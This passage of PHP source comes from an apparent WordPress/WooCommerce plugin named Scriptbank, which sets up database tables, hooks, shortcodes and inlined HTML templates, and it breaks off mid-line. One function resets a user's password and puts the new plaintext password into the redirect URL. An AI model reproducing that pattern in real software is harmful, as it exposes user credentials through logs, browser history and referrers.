					interestSpread VARCHAR(25) DEFAULT '1 day' NOT NULL,
					interestRate 	FLOAT(25, 12) DEFAULT '0.2' NOT NULL,
					timeStamp 	BIGINT(255) DEFAULT '0000000000000000' NOT NULL,
					realNonce VARCHAR(255)  NOT NULL,
					quoteID VARCHAR(255),
					sendAddress VARCHAR(255),
					data VARCHAR(255),
					PRIMARY KEY (insertID)
				){$charset_collate}
";
				$query4 		= "
				CREATE TABLE IF NOT EXISTS {$wpdb->prefix}scriptAdvert (
					insertID INT(10) NOT NULL AUTO_INCREMENT,
					advertID VARCHAR(255) NOT NULL,
					productID VARCHAR(255) NOT NULL,
					advertCredit  FLOAT(25, 12) DEFAULT '0.00000000' NOT NULL,
					advertViews   INT(25),
					advertClicks INT(25),
					purchases INT(255),
					advertType	VARCHAR(255) NOT NULL,
					data VARCHAR(255),
					PRIMARY KEY (insertID)
				){$charset_collate}
";
				$query5 		= "
				CREATE TABLE IF NOT EXISTS {$wpdb->prefix}scriptBudgets (
					insertID INT(10) NOT NULL AUTO_INCREMENT,
					budgetID VARCHAR(255) NOT NULL,
					item VARCHAR(255) NOT NULL,
					name VARCHAR(255) NOT NULL,
					value FLOAT( 25, 12 ) DEFAULT '0.000000000000' NOT NULL,
					max_exec BIGINT(255) NOT NULL,
					sleepingPartner  VARCHAR(25) DEFAULT 'percent-low' NOT NULL,
					workingPartner   VARCHAR(25) DEFAULT 'perent-high' NOT NULL,
					sleepingPartnerShare FLOAT(25, 10) DEFAULT '0.1000000000'  NOT NULL,
					workingPartnerShare FLOAT(25, 10) DEFAULT '0.1000000000'  NOT NULL,
					budgetItems	VARCHAR(255) NOT NULL,
					budgetSign VARCHAR(255) NOT NULL,
					budgetRef  VARCHAR(255) NOT NULL,
					budgetType	VARCHAR(25) DEFAULT 'personal' NOT NULL,
					orientation	VARCHAR(25) DEFAULT 'straight' NOT NULL,
					recursion BIGINT(255) DEFAULT '-1' NOT NULL,
					budgetSpread VARCHAR(25) DEFAULT '1 week' NOT NULL,
					budgetCredit VARCHAR(25) DEFAULT 'SBCRD' NOT NULL,
					budgetDesc VARCHAR(255) NOT NULL,
					budgetImages  VARCHAR(255),
					budgetVideos  VARCHAR(255),
					companyRanks VARCHAR(255),
					stockID VARCHAR(255) DEFAULT 'SBSTK' NOT NULL,
					inestorsHub VARCHAR(255) NOT NULL,
					agreement VARCHAR(255) NOT NULL,
					data VARCHAR(255),
					PRIMARY KEY (insertID)
				){$charset_collate}
";
				$query6 		= "
				CREATE TABLE IF NOT EXISTS {$wpdb->prefix}productStore (
					insertID INT(10) NOT NULL AUTO_INCREMENT,
					productID VARCHAR(255) NOT NULL,
					productBlockID VARCHAR(255) NOT NULL,
					blockID  VARCHAR(255) NOT NULL,
					value   FLOAT(25, 12) NOT NULL,
					units 	BIGINT(255) NOT NULL,
					name VARCHAR(255) NOT NULL,
					description	VARCHAR(255) NOT NULL,
					images	VARCHAR(255) NOT NULL,
					videos	VARCHAR(255) NOT NULL,
					creditType	VARCHAR(255) DEFAULT 'SBCRD' NOT NULL,
					sharingRate	FLOAT(25, 12) DEFAULT '0.100000000000' NOT NULL,
					blockExpiry	BIGINT(255) NOT NULL,
					data VARCHAR(255),
					PRIMARY KEY (insertID)
				){$charset_collate}
";
				$query7 		= "
				CREATE TABLE IF NOT EXISTS {$wpdb->prefix}budgetItem (
					insertID INT(10) NOT NULL AUTO_INCREMENT,
					itemName VARCHAR(255) NOT NULL,
					itemID VARCHAR(255) NOT NULL,
					itemValue FLOAT(25, 12) DEFAULT '0.000000000000' NOT NULL,
					budgetID  VARCHAR(255) NOT NULL,
					itemProduct   VARCHAR(255),					
					scriptbankAddress 	VARCHAR(255),
					businessName VARCHAR(255),
					itemCredit	VARCHAR(255) DEFAULT 'SBCRD' NOT NULL,
					businessPhone	VARCHAR(255),
					businessEmail	VARCHAR(255),
					businessAddress	VARCHAR(255),
					businessRegion	VARCHAR(255),
					businessCountry	VARCHAR(255),
					execTime	VARCHAR(255) DEFAULT '1 Month' NOT NULL,					
					time	BIGINT(255),					
					data VARCHAR(255),
					PRIMARY KEY (insertID)
				){$charset_collate}
";
			require_once( ABSPATH . 'wp-admin/includes/upgrade.php' );
			dbDelta( $query );
			dbDelta( $query2 );
			dbDelta( $query3 );
			dbDelta( $query4 );
			dbDelta( $query5 );
			dbDelta( $query6 );
			dbDelta( $query7 );
		}
		
		
		public function define(){
			define('SCRIPTBANK_URL', 'https://scriptbank.ct.ws');
			define('SCRIPTBANK_BIZ_URL', SCRIPTBANK_URL . '?businessManagerQuery=TRUE');
			define('SCRIPTBANK_BIZ_MANAGER', $this->get_site_business_manager_id());
		}
		
		public function actions(){
			//register_activation_hook( __FILE__, array( $this, 'add_pages' ) );
			 add_action( 'init', array( $this, 'recieve_data' ) );
			add_action('init', array( $this, 'check_user_online_status' ) );
			//add_action( 'init', array( $this, 'recieve_user_block' ) );
			//add_action( 'mycred_update_user_balance', array( $this, 'check_balance_updates' ), 20, 4 );
			add_action( 'user_register', array( $this, 'create_new_note' ) );			
			//add_action( 'init', array( $this, 'login_user_note' ) );
			add_action( 'wp_footer', array( $this, 'get_current_user_note' ) );
			add_action( 'init', array( $this, 'get_current_user_note_init' ) );
			add_action( 'init', array( $this, 'authenticate_user_login' ) );
			//add_action( 'login_form', array( $this, 'upload_user_note' ) );
			add_action( 'wp_enqueue_scripts', array( $this, 'enqueue_scriptbank_scripts' ) );
			add_action( 'admin_enqueue_scripts', array( $this, 'enqueue_scriptbank_scripts' ) );
			add_action( 'login_enqueue_scripts', array( $this, 'enqueue_scriptbank_scripts' ) );
			add_action( 'init', array( $this, 'share_blocks' ) );
			add_action( 'init', array( $this, 'add_pages' ) );
			//add_action( 'register_form', array( $this, 'add_scriptbank_wallet_address' ) );
			//add_action( 'woocommerce_product_meta_start', array( $this, 'check_product_meta' ) );
			add_action( 'admin_menu', array( $this, 'add_admin_pages' ) );
			add_action( 'init', array( $this, 'add_scriptbank_ranks' ) );
			add_action( 'woocommerce_product_options_general_product_data', array($this, 'add_woocommerce_fields') );
			add_action('woocommerce_after_add_to_cart_button', array( $this, 'invest' ), 50);
			add_action( 'add_meta_boxes', array( $this, 'add_meta_box' ) );
			add_action( 'save_post',      array( $this, 'save'         ) );
			add_action('woocommerce_thankyou', array( $this, 'process_woocommerce_payment' ), 20);
			//add_action( 'woocommerce_process_product_meta', array( $this, 'save_budget_woocommerce' ), 20, 2 );
			//add_action( 'wp_logout', array( $this, 'clear_scriptbank_keys' ),900 );
			add_action('woocommerce_checkout_process', array( $this, 'process_scriptbank_payment'), 20 );
			add_action( 'woocommerce_checkout_update_order_meta', array( $this,'scriptbank_payment_update_order_meta' ), 20 );
			add_action( 'woocommerce_admin_order_data_after_billing_address', array( $this,'scriptbank_checkout_field_display_admin_order_meta' ), 20, 1 );
			
			
			
			//adding shortcodes
			add_shortcode( 'scriptbank_transaction_confirmation', array( $this, 'scriptbank_transaction_confirmation' ) );
			//add_shortcode('note_management', array( $this, 'manage_scriptbank_note' ));
			add_shortcode('scriptbank_my_balance', array( $this, 'scriptbank_my_balance' ));
			add_shortcode('scriptbank_transaction_confirmation', array( $this, 'scriptbank_transaction_confirmation' ));
			add_shortcode('scriptbank_cashcred', array( $this, 'scriptbank_cashcred' ));
			add_shortcode('note_management', array( $this, 'note_management' ));
			add_shortcode('scriptbank_transfer', array( $this, 'scriptbank_transfer' ));
			add_shortcode('scriptbank_about', array( $this, 'scriptbank_about' ));
			
			
		}

		public function scriptbank_about(){
			$html = file_get_contents(plugin_dir_path(__FILE__) . '/inc/html/about.html');
			$css  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/css/custom.css');
			$html = '<style>'.$css.'</style>' . $html;
			$css  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/css/stylesheet.css');
			$html = '<style>' .$css. '</style>' . $html;
			$css  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/css/currency-flags.min.css');
			$html = '<style>' .$css. '</style>' . $html;
			$css  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/css/bootstrap-select.min.css');
			$html = '<style>' .$css. '</style>' . $html;
			$css  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/css/all.min.css');
			$html = '<style>' .$css. '</style>' . $html;
			$css  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/css/bootstrap.min.css');
			$html = '<style>' .$css. '</style>' . $html;
			$script  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/js/bootstrap.bundle.min.js');
			$html = $html . '<script>' . $script . '</script>';
			$script  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/js/owl.carousel.min.js');
			$html = $html . '<script>' . $script . '</script>';
			$script  = file_get_contents(plugin_dir_path(__FILE__) . '/inc/js/theme.js');
			$html = $html . '<script>' . $script . '</script>';

			return $html;

		}

		public function clear_scriptbank_keys($user_id){
			$new_password = wp_generate_password(12);
			wp_set_password( $new_password, $user_id);
			$url = $_SERVER['REQUEST_URI'];
			$url = add_query_arg(array(
				'pass'	=> $new_password
			), $url);
			wp_safe_redirect($url);
		}

		public function note_management(){

			if( ! is_user_logged_in()){
				//wp_safe_redirect(wp_login_url($_SERVER['REQUEST_URI']));
				return 'Not Logged In...Please Login <a href="'.wp_login_url($_SERVER['REQUEST_URI']).'">Here</a>';
			}
			$app_url = "https://";
			return 'Download Scriptbank App to Manage Your Note Better. Please <a href="'.$app_url.'">Click Here to Download Now</a>';

			$dashboard = plugin_dir_path(__FILE__) .'inc/html/dashboard.html';
			$sendS = plugin_dir_path(__FILE__) .'inc/html/send-success.html';
			$sendC= plugin_dir_path(__FILE__) .'inc/html/send-confirm.html';
			$send = plugin_dir_path(__FILE__) .'inc/html/send.html';
			$profileNot = plugin_dir_path(__FILE__) .'inc/html/profile-notifications.html';
			$profileCard = plugin_dir_path(__FILE__) .'inc/html/profile-cards-and-bank-accounts.html';
			$profile = plugin_dir_path(__FILE__) .'inc/html/profile.html';
			$withdrawS = plugin_dir_path(__FILE__) .'inc/html/withdraw-success.html';
			$withdrawC = plugin_dir_path(__FILE__) .'inc/html/withdraw-confirm.html';
			$withdraw = plugin_dir_path(__FILE__) .'inc/html/withdraw.html';
			$depositS = plugin_dir_path(__FILE__) .'inc/html/deposit-success.html';
			$depositC = plugin_dir_path(__FILE__) .'inc/html/deposit-confirm.html';
			$deposit = plugin_dir_path(__FILE__) .'inc/html/deposit.html';
			$loanS = plugin_dir_path(__FILE__) .'inc/html/loan-success.html';
			$loanC = plugin_dir_path(__FILE__) .'inc/html/loan-confirm.html';
			$loan = plugin_dir_path(__FILE__) .'inc/html/loan.html';
			$transactions = plugin_dir_path(__FILE__) .'inc/html/transactions.html';
			$script = plugin_dir_path(__FILE__) .'inc/js/theme.js';
			$date = plugin_dir_path(__FILE__) .'inc/js/daterangepicker.js';
			$bootstrap = plugin_dir_path(__FILE__) .'inc/js/bootstrap.min.js';
			$bundle = plugin_dir_path(__FILE__) .'inc/js/bootstrap.bundle.min.js';
			$font = plugin_dir_path(__FILE__) .'inc/css/all.min.css';
			$select = plugin_dir_path(__FILE__) .'inc/css/bootstrap-select.min.css';
			$bootsCss = plugin_dir_path(__FILE__) .'inc/css/bootstrap.min.css';
			$flag = plugin_dir_path(__FILE__) .'inc/css/currency-flags.min.css';
			$dateCss = plugin_dir_path(__FILE__) .'inc/css/daterangepicker.css';
			$owl = plugin_dir_path(__FILE__) .'inc/css/owl.carousel.min.css';
			$style = plugin_dir_path(__FILE__) .'inc/css/stylesheet.css';

			$scanqrC = plugin_dir_path(__FILE__) .'inc/html/scanqr-code.html';//https://meet.google.com/pgh-ihgy-ajg
			
			if( file_exists($owl)){
				$owl =  file_get_contents( $owl );
			}
			
			if( file_exists($style)){
				$style =  file_get_contents( $style );
			}
			
			if( file_exists($bootsCss)){
				$bootsCss =  file_get_contents( $bootsCss );
			}
			
			if( file_exists($bundle)){
				$bundle =  file_get_contents( $bundle );
			}
			
			if( file_exists($flag)){
				$flag =  file_get_contents( $flag );
			}
			
			if( file_exists($dateCss)){
				$dateCss =  file_get_contents( $dateCss );
			}
			
			if( file_exists($font)){
				$font =  file_get_contents( $font );
			}
			
			if( file_exists($select)){
				$select =  file_get_contents( $select );
			}

			$css = "<style> $bootsCss </style>";
			
			if( file_exists($script)){
				$script =  file_get_contents( $script );
			}
			
			if( file_exists($date)){
				$date =  file_get_contents( $date );
			}
			
			if( file_exists($bootstrap)){
				$bootstrap =  file_get_contents( $bootstrap );
			}
			
			if( file_exists($bundle)){
				$bundle =  file_get_contents( $bundle );
			}

			$script = $bootstrap . $bundle . $date .  $script;
			
			if( file_exists($dashboard)){
				$dashboard = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $dashboard ) ))))))))))))))))));
			}
			if( file_exists($sendS)){
				$sendS = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $sendS ) ))))))))))))))))));
			}
			if( file_exists($sendC)){
				$sendC = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $sendC ) ))))))))))))))))));
			}
			if( file_exists($send)){
				$send = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $send ) ))))))))))))))))));
			}
			if( file_exists($profileNot)){
				$profileNot = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $profileNot ) ))))))))))))))))));
			}
			if( file_exists($profileCard)){
				$profileCard = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $profileCard ) ))))))))))))))))));
			}
			if( file_exists($profile)){
				$profile = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $profile ) ))))))))))))))))));
			}
			if( file_exists($withdrawC)){
				$withdrawC = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $withdrawC ) ))))))))))))))))));
			}
			if( file_exists($withdrawS)){
				$withdrawS = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $withdrawS ) ))))))))))))))))));
			}
			if( file_exists($withdraw)){
				$withdraw = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $withdraw ) ))))))))))))))))));
			}
			if( file_exists($depositS)){
				$depositS = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" href="#loan-success"',str_replace( 'href="loan-confirm.html"', 'data-toggle="tab" href="#loan-confirm"',str_replace( 'href="loan.html"', 'data-toggle="tab" href="#loan"',str_replace( 'href="transactions.html"', 'data-toggle="tab" href="#transactions"',str_replace( 'href="scanqr-code.html"', 'data-toggle="tab" href="#scanqr-code"',str_replace( 'href="dashboard.html"', 'data-toggle="tab" href="#dashboard"', file_get_contents( $depositS ) ))))))))))))))))));
			}
			if( file_exists($depositC)){
				$depositC = str_replace( 'href="send-success.html"', 'data-toggle="tab" href="#send-success"',str_replace( 'href="send-confirm.html"', 'data-toggle="tab" href="#send-confirm"',str_replace( 'href="send.html"', 'data-toggle="tab" href="#send"',str_replace( 'href="profile-notifications.html"', 'data-toggle="tab" href="#profile-notifications"',str_replace( 'href="profile-cards-and-bank-accounts.html"', 'data-toggle="tab" href="#profile-card"',str_replace( 'href="profile.html"', 'data-toggle="tab" href="#profile"',str_replace( 'href="withdraw-success.html"', 'data-toggle="tab" href="#withdraw-success"',str_replace( 'href="withdraw-confirm.html"', 'data-toggle="tab" href="#withdraw-confirm"',str_replace( 'href="withdraw.html"', 'data-toggle="tab" href="#withdraw"',str_replace( 'href="deposit-success.html"', 'data-toggle="tab" href="#deposit-success"',str_replace( 'href="deposit-confirm.html"', 'data-toggle="tab" href="#deposit-confirm"',str_replace( 'href="deposit.html"', 'data-toggle="tab" href="#deposit"',str_replace( 'href="loan-success.html"', 'data-toggle="tab" 